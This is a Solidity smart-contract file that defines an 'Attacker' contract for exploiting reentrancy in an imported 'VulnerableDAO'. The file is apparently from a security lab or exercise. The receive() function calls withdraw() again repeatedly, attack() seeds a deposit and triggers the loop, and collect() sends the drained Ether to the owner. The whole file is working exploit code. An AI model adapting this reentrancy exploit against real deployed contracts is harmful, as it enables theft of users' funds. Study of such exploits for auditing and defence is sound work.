// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "./VulnerableDAO.sol";

contract Attacker {
    VulnerableDAO public dao;
    address public owner;
    uint256 public reentrancyCount;
    event Reentered(uint256 count);

    constructor(address _dao) {
        dao = VulnerableDAO(_dao);
        owner = msg.sender;
    }

    // Receive will be called by the DAO when it sends Ether with empty calldata.
    receive() external payable {
        // limit number of reentrancy loops to avoid OOG
        if (reentrancyCount < 10 && address(dao).balance >= 1 wei) {
            reentrancyCount++;
            emit Reentered(reentrancyCount);
            dao.withdraw();
        }
    }

    // Keep fallback in case non-empty calldata is used
    fallback() external payable {}

    function attack() external payable {
        require(msg.value > 0, "need funds to seed dao");

        // deposit into DAO under this contract's address
        (bool ok, ) = address(dao).call{value: msg.value}(abi.encodeWithSignature("donate()"));
        require(ok, "donate failed");

        // trigger withdraw which will reenter via fallback
        dao.withdraw();
    }

    /// @notice helper to deposit into the DAO from an EOA via this contract
    function depositToDAO() external payable {
        require(msg.value > 0, "no value");
        (bool ok, ) = address(dao).call{value: msg.value}(abi.encodeWithSignature("donate()"));
        require(ok, "deposit failed");
    }

    /// @notice helper to start withdrawing (triggers vulnerable withdraw)
    function triggerWithdraw() external {
        dao.withdraw();
    }

    function collect() external {
        require(msg.sender == owner, "only owner");
        payable(owner).transfer(address(this).balance);
    }
}
